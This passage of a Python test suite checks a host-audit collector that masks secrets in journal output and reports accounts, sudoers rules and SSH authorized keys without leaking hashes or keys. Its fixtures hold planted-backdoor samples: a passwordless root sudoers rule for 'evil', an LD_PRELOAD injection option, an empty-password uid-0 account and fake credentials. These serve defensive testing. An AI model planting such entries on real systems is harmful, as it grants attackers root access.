        self.assertEqual(end["truncated_reason"], "size")
        self.assertEqual(len(content), 990)  # whole lines only

    def test_time_limit_kills_a_silent_command(self):
        self.install(b"#!/bin/sh\necho started\nexec sleep 30\n")
        began = time.monotonic()
        code, timed_out, records = self.run_command(seconds=1)
        self.assertLess(time.monotonic() - began, 10)
        self.assertTrue(timed_out)
        ((_, content, end),) = sources(records).values()
        self.assertEqual(content, b"started\n")
        self.assertEqual(end["truncated_reason"], "time")

    def test_missing_command_is_recorded(self):
        code, _, records = self.run_command()
        self.assertIsNone(code)
        self.assertEqual(
            named(records, "command_unavailable")[0]["data"]["reason"], "not installed"
        )

    def test_refuses_an_executable_others_can_change(self):
        self.install(FAKE_JOURNALCTL, mode=0o775)
        code, _, records = self.run_command()
        self.assertIsNone(code)
        reason = named(records, "command_unavailable")[0]["data"]["reason"]
        self.assertIn("writable by group or others", reason)
        self.assertEqual(sources(records), {})


class JournalTests(FixtureRoot):
    def setUp(self):
        super().setUp()
        self.collector = load_collector(self.root)

    def test_auth_journal_asks_for_auth_facilities_in_the_window(self):
        target = self.write("usr/bin/journalctl", FAKE_JOURNALCTL)
        target.chmod(0o755)
        records = collect(self.root, ["auth_journal"], days=1)
        ((start, content, _),) = sources(records).values()
        argv = start["meta"]["argv"]
        self.assertIn("--output=json", argv)
        self.assertEqual(argv[-2:], ["SYSLOG_FACILITY=4", "SYSLOG_FACILITY=10"])
        since = [a for a in argv if a.startswith("--since=@")][0]
        # The clock now, not NOW: that was read when this file was loaded, which in a long or
        # shuffled run can be more than a minute before this test.
        self.assertAlmostEqual(int(since[len("--since=@") :]), time.time() - DAY, delta=60)
        self.assertIn("--all", argv)  # else fields over 4 KiB become null
        fields = [a for a in argv if a.startswith("--output-fields=")][0]
        self.assertNotIn("_CMDLINE", fields)
        self.assertEqual(records[-1]["modules"]["auth_journal"]["status"], "ok")

    def test_byte_array_fields_are_masked(self):
        message = list(b"login password=hunter2 \xff")
        line = json.dumps({"MESSAGE": message, "_PID": "1"}).encode() + b"\n"
        masker = self.collector.Masker()
        out = json.loads(self.collector.mask_journal_line(line, masker))
        self.assertEqual(bytes(out["MESSAGE"]), b"login password=[MASKED:password] \xff")
        self.assertEqual(masker.counts, {"password": 1})

    def test_repeated_fields_are_masked_too(self):
        line = json.dumps({"X": [list(b"token=abc"), "secret=xyz"]}).encode() + b"\n"
        masker = self.collector.Masker()
        out = json.loads(self.collector.mask_journal_line(line, masker))
        self.assertEqual(bytes(out["X"][0]), b"token=[MASKED:password]")
        self.assertEqual(out["X"][1], "secret=[MASKED:password]")

    def test_masks_values_not_json_text(self):
        message = 'sudo: COMMAND=/usr/bin/mysql -p"two words" -e "select 1"'
        line = json.dumps({"MESSAGE": message, "_PID": "7"}).encode() + b"\n"
        out = json.loads(self.collector.mask_journal_line(line, self.collector.Masker()))
        self.assertEqual(
            out["MESSAGE"], 'sudo: COMMAND=/usr/bin/mysql -p[MASKED:mysql_password] -e "select 1"'
        )
        self.assertEqual(out["_PID"], "7")

    def test_unquoted_secret_cannot_swallow_json(self):
        line = b'{"MESSAGE":"mysql -pS3cret","_PID":"7"}\n'
        out = json.loads(self.collector.mask_journal_line(line, self.collector.Masker()))
        self.assertEqual(out, {"MESSAGE": "mysql -p[MASKED:mysql_password]", "_PID": "7"})

    def test_key_logged_across_entries_stays_masked(self):
        masker = self.collector.Masker()
        lines = [
            {"MESSAGE": "-----BEGIN OPENSSH PRIVATE KEY-----", "_PID": "1"},
            {"MESSAGE": "b3BlbnNzaC1rZXktdjEAAAAA", "_PID": "1"},
            {"MESSAGE": "-----END OPENSSH PRIVATE KEY-----", "_PID": "1"},
            {"MESSAGE": "after", "_PID": "1"},
        ]
        out = [
            json.loads(self.collector.mask_journal_line(json.dumps(e).encode() + b"\n", masker))
            for e in lines
        ]
        self.assertEqual([e["MESSAGE"] for e in out], ["[MASKED:private_key]", "", "", "after"])
        self.assertEqual([e["_PID"] for e in out], ["1"] * 4)  # other fields unaffected
        self.assertEqual(masker.counts, {"private_key": 1})

    def test_fake_key_start_in_the_journal_hides_nothing_after_it(self):
        masker = self.collector.Masker()
        entries = [
            {"MESSAGE": "-----BEGIN OPENSSH PRIVATE KEY-----"},
            {"MESSAGE": "Accepted password for root from 198.51.100.7 port 4711 ssh2"},
        ]
        out = [
            json.loads(self.collector.mask_journal_line(json.dumps(e).encode() + b"\n", masker))
            for e in entries
        ]
        self.assertEqual(out[1], entries[1])
        self.assertEqual(masker.counts, {"private_key": 1, "private_key_unterminated": 1})

    def test_any_unparseable_line_is_withheld(self):
        out = self.collector.mask_journal_line(b"not json password=x\n", self.collector.Masker())
        self.assertEqual(out, b"[MASKED:unparsed_line 20 bytes]\n")

    def test_unparseable_line_with_arrays_is_withheld(self):
        masker = self.collector.Masker()
        out = self.collector.mask_journal_line(b'{"M":[104,105], broken\n', masker)
        self.assertEqual(out, b"[MASKED:unparsed_line 23 bytes]\n")

    def test_plain_lines_pass_through(self):
        line = b'{"MESSAGE":"Accepted publickey for jch","_AUDIT_SESSION":"5"}\n'
        self.assertEqual(self.collector.mask_journal_line(line, self.collector.Masker()), line)


class ResourceTests(FixtureRoot):
    def test_trailer_reports_peak_memory(self):
        records = collect(self.root, [])
        resources = records[-1]["resources"]
        self.assertGreater(resources["peak_rss_kb"], 0)
        self.assertIn("commands_peak_rss_kb", resources)

    def test_manifest_lists_the_allowed_commands(self):
        manifest = collect(self.root, [])[0]
        self.assertEqual(
            manifest["commands_allowed"],
            {
                "journalctl": ["/usr/bin/journalctl", "/bin/journalctl"],
                "nft": ["/usr/sbin/nft", "/sbin/nft"],
                "iptables-legacy-save": [
                    "/usr/sbin/iptables-legacy-save",
                    "/sbin/iptables-legacy-save",
                ],
                "ip6tables-legacy-save": [
                    "/usr/sbin/ip6tables-legacy-save",
                    "/sbin/ip6tables-legacy-save",
                ],
                "sudo": ["/usr/bin/sudo", "/bin/sudo"],
                "systemctl": ["/usr/bin/systemctl", "/bin/systemctl"],
            },
        )


# --- PR 1.2: accounts and access -----------------------------------------------------

ED25519 = "AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl"
ED25519_FP = "SHA256:+DiY3wvvV6TuJJhbpZisF/zLDA0zPMSvHdkr4UvCOqU"  # ssh-keygen -lf
SHA512_HASH = "$6$saltsalt$" + "x" * 86
# Real OpenSSH certificates (ssh-keygen -s); a certificate's fingerprint is
# its plain key's: ssh-keygen -lf gives the same for the key and the cert.
ED25519_CERT = (
    "AAAAIHNzaC1lZDI1NTE5LWNlcnQtdjAxQG9wZW5zc2guY29tAAAAII/S9Q/WcHPzQr5Kav/ZZkd8qYw8"
    "byOdqsOFnwOgBFSHAAAAINQeF0lVFvOIeCp1UHjzXXSeCwwAdD32kn8IZPe0Wn+yAAAAAAAAAAAAAAAB"
    "AAAAA2lkMQAAAAcAAAADamNoAAAAAAAAAAD//////////wAAAAAAAACCAAAAFXBlcm1pdC1YMTEtZm9y"
    "d2FyZGluZwAAAAAAAAAXcGVybWl0LWFnZW50LWZvcndhcmRpbmcAAAAAAAAAFnBlcm1pdC1wb3J0LWZv"
    "cndhcmRpbmcAAAAAAAAACnBlcm1pdC1wdHkAAAAAAAAADnBlcm1pdC11c2VyLXJjAAAAAAAAAAAAAAAz"
    "AAAAC3NzaC1lZDI1NTE5AAAAIGGWE5avKjZdK2uynAxWWzQ1QB0AwlBn1KzXLGMZaSMxAAAAUwAAAAtz"
    "c2gtZWQyNTUxOQAAAEBqKcbKX3xw0HA4syd233vGiiuJv2XJ+4cuJEwG3gVcA6P5Ch51QrG8dk04oS4h"
    "C1tN2F6AMq9WTshjDB4NXy0P"
)
ED25519_CERT_FP = "SHA256:WZRADrLxX2iLOFnHtOMdDEqFIh4HHjby+TFXwyjKpu8"
RSA_CERT = (
    "AAAAHHNzaC1yc2EtY2VydC12MDFAb3BlbnNzaC5jb20AAAAgLi/4clNkpYv4AS3n1RimDkLkbDf3jkmA"
    "qeETQOZhehUAAAADAQABAAABAQDLmyLxu/CpCPMq7RgAbFuokEpOqcgw3zwvlFdo2gc5z4wE/odHwZR2"
    "mDXNJusgviOjP6J8sh+N2azAjFQHP3D7clw926AxBh+hXUPXbBk52OJZxWk/C6UYh4ZXENleWRJQ5s1l"
    "MJUuW+5S1OUf09olSsmNkt5OLBLBp58Y/O0Ntqogt6HIEOxx28u0p7IK5z2IjK0OCWOBYaIry9oNlcly"
    "0cB4s1Je2EDEUzoE9EMujrwGpw1XKY3BbtSbG3B0McJB1xRsDvn4xfWgTgUzIPFUZ+253xhoBYV6fUqJ"
    "DxOhllRIj4AHq3UFvQZVLJTPt5oiYsN9Qq+6U9lZnVKQylDDAAAAAAAAAAAAAAABAAAAA2lkMgAAAAcA"
    "AAADamNoAAAAAAAAAAD//////////wAAAAAAAACCAAAAFXBlcm1pdC1YMTEtZm9yd2FyZGluZwAAAAAA"
    "AAAXcGVybWl0LWFnZW50LWZvcndhcmRpbmcAAAAAAAAAFnBlcm1pdC1wb3J0LWZvcndhcmRpbmcAAAAA"
    "AAAACnBlcm1pdC1wdHkAAAAAAAAADnBlcm1pdC11c2VyLXJjAAAAAAAAAAAAAAAzAAAAC3NzaC1lZDI1"
    "NTE5AAAAIGGWE5avKjZdK2uynAxWWzQ1QB0AwlBn1KzXLGMZaSMxAAAAUwAAAAtzc2gtZWQyNTUxOQAA"
    "AEDLi95VbgDXTQ8bfiVAQGuGEATTDT+aAOSS7wbzBOAxBzwepm+bn293LuqRbtYnFYW+YPTVgRPg3TUU"
    "sB1nAqME"
)
RSA_CERT_FP = "SHA256:ctvaWHlPTcyYqK1Yu3famfZeo6pfp2KLhXJ0kuSKIGE"
YESCRYPT_HASH = "$y$j9T$salt$" + "y" * 43

PASSWD = (
    "root:x:0:0:root:/root:/bin/bash\n"
    "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
    "jch:x:1000:1000:John Example,,,:/home/jch:/bin/bash\n"
    "toor:" + SHA512_HASH + ":0:0::/root:/bin/sh\n"
    "broken line with no fields\n"
)
SHADOW = (
    "root:*:19820:0:99999:7:::\n"
    "daemon:!!:19820::::::\n"
    "jch:" + YESCRYPT_HASH + ":20000:0:99999:7::20500:\n"
    "toor::20001:0:99999:7:::\n"
    "locked:!" + SHA512_HASH + ":20002:0:99999:7:::\n"
)
GROUP = "root:x:0:\nsudo:x:27:jch,toor\ndocker:x:999:\n"


def records_named(records, name):
    return [r["data"] for r in named(records, name)]


class PasswordStatusTests(unittest.TestCase):
    def setUp(self):
        self.collector = load_collector("/")

    def test_statuses_and_algorithms(self):
        cases = {
            "": {"status": "empty"},
            "*": {"status": "no_password"},
            "!!": {"status": "no_password"},
            "!*": {"status": "no_password"},
            "*LK*": {"status": "no_password"},
            SHA512_HASH: {"status": "set", "algorithm": "sha512"},
            "!" + SHA512_HASH: {"status": "locked", "algorithm": "sha512"},
            YESCRYPT_HASH: {"status": "set", "algorithm": "yescrypt"},
            "$1$salt$hash": {"status": "set", "algorithm": "md5"},
            "$2b$12$" + "z" * 53: {"status": "set", "algorithm": "bcrypt"},
            "abcdefghijklm": {"status": "set", "algorithm": "des"},
            "something-else": {"status": "set", "algorithm": "unknown"},
        }
        for field, expected in cases.items():
            self.assertEqual(self.collector.password_status(field), expected, field)


class AccountsTests(FixtureRoot):
    def setUp(self):
        super().setUp()
        self.write("etc/passwd", PASSWD.encode())
        self.write("etc/shadow", SHADOW.encode())
        self.write("etc/group", GROUP.encode())

    def test_accounts_without_gecos_and_password_field_as_status(self):
        records = collect(self.root, ["accounts"])
        accounts = {a["name"]: a for a in records_named(records, "account")}
        self.assertEqual(
            accounts["jch"],
            {
                "name": "jch",
                "uid": 1000,
                "gid": 1000,
                "home": "/home/jch",
                "shell": "/bin/bash",
                "line": 3,
                "password": {"status": "shadowed"},
            },
        )
        # A hash in /etc/passwd itself is reduced to its status too.
        self.assertEqual(accounts["toor"]["password"], {"status": "set", "algorithm": "sha512"})
        malformed = records_named(records, "malformed_lines")
        self.assertEqual(malformed, [{"path": "/etc/passwd", "lines": [5]}])
        self.assertEqual(records[-1]["modules"]["accounts"]["status"], "ok")

    def test_shadow_sends_status_and_dates_never_hashes(self):
        out = io.BytesIO()
        load_collector(self.root).main(settings(["accounts"]), out=out)
        raw = gzip.decompress(out.getvalue())
        for secret in (b"saltsalt", b"xxxxxxxx", b"yyyyyyyy", b"$6$", b"$y$", b"John Example"):
            self.assertNotIn(secret, raw)
        records = [json.loads(line) for line in raw.splitlines()]
        status = {s["name"]: s for s in records_named(records, "password_status")}
        self.assertEqual(status["root"]["status"], "no_password")
        self.assertEqual(status["daemon"]["status"], "no_password")
        self.assertEqual(status["toor"]["status"], "empty")
        self.assertEqual(status["locked"]["status"], "locked")
        jch = status["jch"]
        self.assertEqual((jch["status"], jch["algorithm"]), ("set", "yescrypt"))
        self.assertEqual(jch["last_change"], "2024-10-04")
        self.assertEqual(jch["expire"], "2026-02-16")
        self.assertIsNone(jch["inactive_days"])

    def test_account_files_and_groups(self):
        records = collect(self.root, ["accounts"])
        paths = [f["path"] for f in records_named(records, "account_file")]
        self.assertEqual(paths, ["/etc/passwd", "/etc/group", "/etc/shadow"])
        groups = {g["name"]: g["members"] for g in records_named(records, "group")}
        self.assertEqual(groups["sudo"], ["jch", "toor"])

    def test_unreadable_shadow_is_recorded(self):
        os.remove(Path(self.root, "etc/shadow"))
        records = collect(self.root, ["accounts"])
        self.assertEqual(records_named(records, "unreadable_file")[0]["path"], "/etc/shadow")

    def test_oversized_account_file_is_read_to_whole_lines(self):
        collector = load_collector(self.root)
        collector.ACCOUNT_FILE_BYTES = len(PASSWD.splitlines(keepends=True)[0]) + 10
        out = io.BytesIO()
        collector.main(settings(["accounts"]), out=out)
        records = [json.loads(line) for line in gzip.decompress(out.getvalue()).splitlines()]
        self.assertEqual([a["name"] for a in records_named(records, "account")], ["root"])
        gaps = {g["path"] for g in records_named(records, "incomplete_file")}
        self.assertIn("/etc/passwd", gaps)

    def test_unreadable_group_file_is_recorded(self):
        os.remove(Path(self.root, "etc/group"))
        records = collect(self.root, ["accounts"])
        self.assertEqual(records_named(records, "unreadable_file")[0]["path"], "/etc/group")

    def test_shell_history_metadata_only(self):
        self.write("home/jch/.bash_history", b"mysql -pS3cret\n")
        Path(self.root, "root").mkdir()
        os.symlink("/dev/null", Path(self.root, "root/.bash_history"))
        out = io.BytesIO()
        load_collector(self.root).main(settings(["accounts"]), out=out)
        raw = gzip.decompress(out.getvalue())
        self.assertNotIn(b"mysql", raw)
        records = [json.loads(line) for line in raw.splitlines()]
        history = {h["path"]: h for h in records_named(records, "shell_history")}
        self.assertEqual(history["/root/.bash_history"]["link_target"], "/dev/null")
        self.assertEqual(history["/root/.bash_history"]["accounts"], ["root", "toor"])
        self.assertEqual(history["/home/jch/.bash_history"]["size"], 15)


class SudoersTests(FixtureRoot):
    def test_follows_includes_and_marks_what_sudo_reads(self):
        self.write(
            "etc/sudoers", b"root ALL=(ALL) ALL\n@includedir /etc/sudoers.d\n#include extra\n"
        )
        self.write("etc/extra", b"jch ALL=(ALL) NOPASSWD: ALL\n")
        self.write("etc/sudoers.d/deploy", b"deploy ALL=(root) /usr/bin/systemctl\n")
        self.write("etc/sudoers.d/old.bak", b"evil ALL=(ALL) NOPASSWD: ALL\n")
        records = collect(self.root, ["sudoers"])
        self.assertEqual(
            sorted(sources(records)),
            ["/etc/extra", "/etc/sudoers", "/etc/sudoers.d/deploy", "/etc/sudoers.d/old.bak"],
        )
        (included,) = records_named(records, "include_dir")
        self.assertEqual(
            included["files"],
            [{"name": "deploy", "sudo_reads": True}, {"name": "old.bak", "sudo_reads": False}],
        )

    def test_config_links_are_followed_inside_the_system(self):
        self.write("etc/authselect/sudoers", b"root ALL=(ALL) ALL\n")
        os.symlink("authselect/sudoers", Path(self.root, "etc/sudoers"))
        records = collect(self.root, ["sudoers"])
        (link,) = records_named(records, "config_link")
        self.assertEqual(link["resolved"], "/etc/authselect/sudoers")
        self.assertEqual(sorted(sources(records)), ["/etc/authselect/sudoers"])

    def test_escaped_include_paths(self):
        self.write("etc/sudoers", b"@include /etc/sudoers\\ local\n")
        self.write("etc/sudoers local", b"jch ALL=(ALL) NOPASSWD: ALL\n")
        records = collect(self.root, ["sudoers"])
        self.assertEqual(sorted(sources(records)), ["/etc/sudoers", "/etc/sudoers local"])

    def test_config_text_only_from_system_locations(self):
        self.write("etc/sudoers", b"#include /opt/app/sudoers\n@includedir /etc/sudoers.d\n")
        self.write("opt/app/sudoers", b"app ALL=(ALL) NOPASSWD: ALL\n")
        self.write("etc/sudoers.d/linked-src", b"x ALL=(ALL) ALL\n")
        os.link(
            Path(self.root, "etc/sudoers.d/linked-src"), Path(self.root, "etc/sudoers.d/linked")
        )
        records = collect(self.root, ["sudoers"])
        self.assertEqual(sorted(sources(records)), ["/etc/sudoers"])
        reasons = {r["path"]: r["reason"] for r in records_named(records, "unreadable_file")}
        self.assertIn("outside the system locations", reasons["/opt/app/sudoers"])
        self.assertIn("hard-linked", reasons["/etc/sudoers.d/linked"])

    def test_hard_links_from_packages_under_usr_are_read(self):
        self.write("usr/share/crypto-policies/DEFAULT/opensshserver.txt", b"Ciphers aes256-gcm\n")
        os.link(
            Path(self.root, "usr/share/crypto-policies/DEFAULT/opensshserver.txt"),
            Path(self.root, "usr/share/crypto-policies/FUTURE-opensshserver.txt"),
        )
        self.write("etc/ssh/sshd_config", b"Include /usr/share/crypto-policies/DEFAULT/*.txt\n")
        for owner, expected in ((os.getuid(), True), (os.getuid() + 1, False)):
            collector = load_collector(self.root)
            # Package files are root's; a hard link to a user's file is the
            # user's, so it is never read.
            collector.PACKAGE_OWNER_UID = owner
            out = io.BytesIO()
            collector.main(settings(["ssh"]), out=out)
            records = [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]
            sent = "/usr/share/crypto-policies/DEFAULT/opensshserver.txt" in sources(records)
            self.assertEqual(sent, expected, owner)

    def test_no_hard_link_is_read_when_the_keyring_search_was_cut_short(self):
        # A pacman.conf past the include limit may name a keyring the search missed: a copy of
        # its key under /usr, hard-linked, mustn't be read under another name.
        self.write("usr/share/crypto-policies/DEFAULT/opensshserver.txt", b"Ciphers aes256-gcm\n")
        os.link(
            Path(self.root, "usr/share/crypto-policies/DEFAULT/opensshserver.txt"),
            Path(self.root, "usr/share/crypto-policies/FUTURE-opensshserver.txt"),
        )
        self.write("etc/ssh/sshd_config", b"Include /usr/share/crypto-policies/DEFAULT/*.txt\n")
        many = b"".join(b"Include = /etc/pacman.d/g%d/*\n" % i for i in range(300))
        self.write("etc/pacman.conf", b"[core]\n" + many)
        collector = load_collector(self.root)
        collector.PACKAGE_OWNER_UID = os.getuid()
        out = io.BytesIO()
        collector.main(settings(["ssh"]), out=out)
        records = [json.loads(x) for x in gzip.decompress(out.getvalue()).splitlines()]
        self.assertNotIn("/usr/share/crypto-policies/DEFAULT/opensshserver.txt", sources(records))
        self.assertFalse(collector.KEYRING_SEARCH["complete"])

    def test_an_include_the_keyring_search_cant_read_leaves_it_incomplete(self):
        collector = load_collector(self.root)
        collector.gnupg_private_files()
        self.assertTrue(collector.KEYRING_SEARCH["complete"])  # no pacman.conf: nothing missed
        self.write("srv/options.conf", b"GPGDir = /srv/keys\n")
        self.write("etc/pacman.conf", b"[options]\nInclude = /srv/options.conf\n")
        collector.gnupg_private_files()
        self.assertFalse(collector.KEYRING_SEARCH["complete"])
        self.write("etc/pacman.conf", b"[options]\nInclude = /etc/pacman.d/gone.conf\n")
        collector.gnupg_private_files()
        self.assertFalse(collector.KEYRING_SEARCH["complete"])
        self.write("etc/pacman.conf", b"[options]\nSigLevel = Required\n")
        collector.gnupg_private_files()
        self.assertTrue(collector.KEYRING_SEARCH["complete"])

    def test_large_included_directory_is_read_incrementally(self):
        self.write("etc/sudoers", b"@includedir /etc/sudoers.d\n")
        for index in range(5):
            self.write(f"etc/sudoers.d/f{index}", b"x ALL=(ALL) ALL\n")
        collector = load_collector(self.root)
        collector.MAX_DIR_FILES = 2
        out = io.BytesIO()
        collector.main(settings(["sudoers"]), out=out)
        records = [json.loads(line) for line in gzip.decompress(out.getvalue()).splitlines()]
        (listing,) = records_named(records, "include_dir")
        self.assertEqual((len(listing["files"]), listing["truncated"]), (2, True))

    def test_include_loop_ends(self):
        self.write("etc/sudoers", b"#include /etc/sudoers\n")
        records = collect(self.root, ["sudoers"])
        self.assertEqual(sorted(sources(records)), ["/etc/sudoers"])
        self.assertEqual(records[-1]["status"], "complete")


class SshTests(FixtureRoot):
    def setUp(self):
        super().setUp()
        self.write("etc/passwd", PASSWD.encode())

    def keys(self, records):
        return records_named(records, "authorized_key")

    def test_includes_and_default_key_locations(self):
        self.write("etc/ssh/sshd_config", b"Include sshd_config.d/*.conf\nPermitRootLogin no\n")
        self.write("etc/ssh/sshd_config.d/10-a.conf", b"PasswordAuthentication no\n")
        self.write("home/jch/.ssh/authorized_keys", f"ssh-ed25519 {ED25519} jch@laptop\n".encode())
        records = collect(self.root, ["ssh"])
        self.assertEqual(
            sorted(sources(records)), ["/etc/ssh/sshd_config", "/etc/ssh/sshd_config.d/10-a.conf"]
        )
        locations = records_named(records, "authorized_keys_locations")[0]["patterns"]
        self.assertEqual(locations, [".ssh/authorized_keys", ".ssh/authorized_keys2"])
        (key,) = self.keys(records)
        self.assertEqual(key["fingerprint"], ED25519_FP)
        self.assertEqual((key["account"], key["comment"], key["line"]), ("jch", "jch@laptop", 1))

    def test_custom_key_file_locations(self):
        self.write("etc/ssh/sshd_config", b"AuthorizedKeysFile /etc/ssh/keys/%u .ssh/extra_keys\n")
        self.write("etc/ssh/keys/root", f"ssh-ed25519 {ED25519}\n".encode())
        self.write("home/jch/.ssh/extra_keys", f"ssh-ed25519 {ED25519}\n".encode())
        self.write("home/jch/.ssh/authorized_keys", f"ssh-ed25519 {ED25519}\n".encode())
        records = collect(self.root, ["ssh"])
        found = sorted((k["account"], k["path"]) for k in self.keys(records))
        # Not the default file: sshd wouldn't read it with this configuration.
        self.assertEqual(
            found, [("jch", "/home/jch/.ssh/extra_keys"), ("root", "/etc/ssh/keys/root")]
        )

    def test_options_comment_and_non_key_lines(self):
        self.write("etc/ssh/sshd_config", b"")
        lines = (
            f'from="10.0.0.0/8",command="backup --token=abc123 now",no-pty ssh-ed25519 {ED25519}'
            f" deploy key\n"
            "-----BEGIN OPENSSH PRIVATE KEY-----\n"
            f"ssh-rsa {ED25519} mislabelled\n"
        )
        self.write("root/.ssh/authorized_keys", lines.encode())
        out = io.BytesIO()
        load_collector(self.root).main(settings(["ssh"]), out=out)
        raw = gzip.decompress(out.getvalue())
        self.assertNotIn(ED25519.encode(), raw)
        self.assertNotIn(b"abc123", raw)
        self.assertNotIn(b"BEGIN", raw)
        records = [json.loads(line) for line in raw.splitlines()]
        # root and toor share /root, so each key is reported for both accounts.
        first, second = [k for k in self.keys(records) if k["account"] == "root"]
        self.assertEqual(
            first["options"],
            [
                {"name": "from", "value": "10.0.0.0/8"},
                {"name": "command", "value": "backup --token=[MASKED:password] now"},
                {"name": "no-pty"},
            ],
        )
        self.assertEqual(first["comment"], "deploy key")
        self.assertEqual(second["embedded_type"], "ssh-ed25519")  # the line says ssh-rsa
        facts = records_named(records, "authorized_keys_file")
        self.assertEqual([f["account"] for f in facts], ["root", "toor"])
        self.assertEqual((facts[0]["keys"], facts[0]["lines_not_keys"]), (2, [2]))

    def test_global_none_disables_default_key_files(self):
        self.write("etc/ssh/sshd_config", b"AuthorizedKeysFile none\n")
        self.write("home/jch/.ssh/authorized_keys", f"ssh-ed25519 {ED25519}\n".encode())
        records = collect(self.root, ["ssh"])
        self.assertEqual(self.keys(records), [])
        locations = records_named(records, "authorized_keys_locations")[0]
        self.assertEqual((locations["patterns"], locations["global_set"]), ([], True))

    def test_match_location_adds_to_the_defaults(self):
        self.write(
            "etc/ssh/sshd_config",
            b"PermitRootLogin no\nMatch User deploy\n    AuthorizedKeysFile /etc/ssh/deploy_keys\n",
        )
        self.write("home/jch/.ssh/authorized_keys", f"ssh-ed25519 {ED25519}\n".encode())
        records = collect(self.root, ["ssh"])
        locations = records_named(records, "authorized_keys_locations")[0]
        self.assertEqual(
            locations["patterns"],
            [".ssh/authorized_keys", ".ssh/authorized_keys2", "/etc/ssh/deploy_keys"],
        )
        self.assertEqual(locations["match"], ["/etc/ssh/deploy_keys"])
        self.assertEqual([k["account"] for k in self.keys(records)], ["jch"])

    def test_first_global_value_wins_through_includes(self):
        self.write(
            "etc/ssh/sshd_config",
            b"Include /etc/ssh/sshd_config.d/*.conf\nAuthorizedKeysFile .ssh/later\n",
        )
        self.write("etc/ssh/sshd_config.d/10.conf", b"AuthorizedKeysFile .ssh/first\n")
        records = collect(self.root, ["ssh"])
        locations = records_named(records, "authorized_keys_locations")[0]
        self.assertEqual(locations["patterns"], [".ssh/first"])

    def test_tab_before_the_comment(self):
        self.write("etc/ssh/sshd_config", b"")
        self.write(
            "home/jch/.ssh/authorized_keys", f"ssh-ed25519\t{ED25519}\tjch@laptop\n".encode()
        )
        (key,) = self.keys(collect(self.root, ["ssh"]))
        self.assertEqual((key["fingerprint"], key["comment"]), (ED25519_FP, "jch@laptop"))

    def test_option_values_are_decoded_before_masking(self):
        collector = load_collector(self.root)
        options = collector.ssh_key_options(
            'command="backup --password=\\"first TAILSECRET\\"",'
            'environment="APP_PASSWORD=first TAILSECRET",environment="LANG=C.UTF-8",'
            "ghp_" + "a" * 36 + "=x,"
            'environment="MYSQL_PWD=hunter2",environment="mysql_pwd=hunter2",'
            'environment="PWD=/srv/app",environment="hunter2-no-equals",'
            'environment="LD_PRELOAD=/opt/evil/x.so",'
            'unknown-option="backup --password=\\"first TAILSECRET\\""'
        )
        self.assertNotIn("TAILSECRET", json.dumps(options))
        self.assertNotIn("a" * 36, json.dumps(options))
        self.assertEqual(options[0]["value"], "backup --password=[MASKED:password]")
        self.assertEqual(
            options[1], {"name": "environment", "variable": "APP_PASSWORD", "value_length": 16}
        )
        self.assertEqual(
            options[2], {"name": "environment", "variable": "LANG", "value": "C.UTF-8"}
        )
        self.assertEqual(options[3], {"known": False, "length": 42})
        self.assertNotIn("hunter2", json.dumps(options))
        # Only allow-listed variables' values are sent; the rest, length only.
        self.assertEqual(
            options[4], {"name": "environment", "variable": "MYSQL_PWD", "value_length": 7}
        )
        self.assertEqual(options[5]["value_length"], 7)
        self.assertEqual(options[6], {"name": "environment", "variable": "PWD", "value_length": 8})
        self.assertEqual(options[7], {"name": "environment", "variable": None, "value_length": 17})
        self.assertEqual(options[8]["value"], "/opt/evil/x.so")
        self.assertEqual(options[9]["known"], False)

    def test_certificates_fingerprint_their_key_like_openssh(self):
        collector = load_collector(self.root)
        for line, fingerprint in (
            ("ssh-ed25519-cert-v01@openssh.com " + ED25519_CERT, ED25519_CERT_FP),
            ("ssh-rsa-cert-v01@openssh.com " + RSA_CERT, RSA_CERT_FP),
        ):
            key = collector.parse_authorized_key(line)
            self.assertEqual((key["fingerprint"], key["certificate"]), (fingerprint, True))

    def test_security_key_certificate_types(self):
        collector = load_collector(self.root)

        def string(data):
            return len(data).to_bytes(4, "big") + data

        cert_type = "sk-ssh-ed25519-cert-v01@openssh.com"
        fields = string(b"\x01" * 32) + string(b"ssh:")
        blob = string(cert_type.encode()) + string(b"nonce") + fields + string(b"rest")
        line = cert_type + " " + base64.b64encode(blob).decode()
        key = collector.parse_authorized_key(line)
        plain = string(b"sk-ssh-ed25519@openssh.com") + fields
        expected = base64.b64encode(hashlib.sha256(plain).digest()).decode().rstrip("=")
        self.assertEqual(key["fingerprint"], "SHA256:" + expected)
        self.assertTrue(
            collector._SSH_KEY_TYPE.match("sk-ecdsa-sha2-nistp256-cert-v01@openssh.com")
        )

    def test_blob_with_no_key_inside_is_not_a_key(self):
        collector = load_collector(self.root)
        self.assertIsNone(collector.parse_authorized_key("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 x"))
        self.assertIsNotNone(collector.parse_authorized_key(f"ssh-ed25519 {ED25519} x"))

    def test_blob_that_is_not_a_key_is_not_echoed(self):
        self.write("etc/ssh/sshd_config", b"")
        inner = b"password=example-secret"
        blob = base64.b64encode(len(inner).to_bytes(4, "big") + inner + b"rest").decode()
        self.write("home/jch/.ssh/authorized_keys", f"ssh-ed25519 {blob}\n".encode())
        out = io.BytesIO()
        load_collector(self.root).main(settings(["ssh"]), out=out)
        raw = gzip.decompress(out.getvalue())
        self.assertNotIn(b"example-secret", raw)
        records = [json.loads(line) for line in raw.splitlines()]
        self.assertEqual(self.keys(records), [])
        (facts,) = records_named(records, "authorized_keys_file")
        self.assertEqual(facts["lines_not_keys"], [1])

    def test_keys_through_a_linked_ssh_directory_are_listed(self):
        # sshd follows the link, so these keys grant access: they must show.
        self.write("etc/ssh/sshd_config", b"")
        self.write("srv/elsewhere/authorized_keys", f"ssh-ed25519 {ED25519}\n".encode())
        Path(self.root, "home/jch").mkdir(parents=True)
        os.symlink("../../srv/elsewhere", Path(self.root, "home/jch/.ssh"))
        records = collect(self.root, ["ssh"])
        (key,) = self.keys(records)
        self.assertEqual(key["path"], "/home/jch/.ssh/authorized_keys")
        self.assertEqual(key["resolved"], "/srv/elsewhere/authorized_keys")
        self.assertEqual(key["fingerprint"], ED25519_FP)
        (link,) = records_named(records, "authorized_keys_link")
        self.assertEqual(
            link["links"], [{"path": "/home/jch/.ssh", "target": "../../srv/elsewhere"}]
        )
        (ssh_dir,) = [d for d in records_named(records, "ssh_dir") if d["path"] == "/home/jch/.ssh"]
        self.assertEqual(ssh_dir["type"], "l")

    def test_keys_in_a_linked_key_file_are_listed(self):
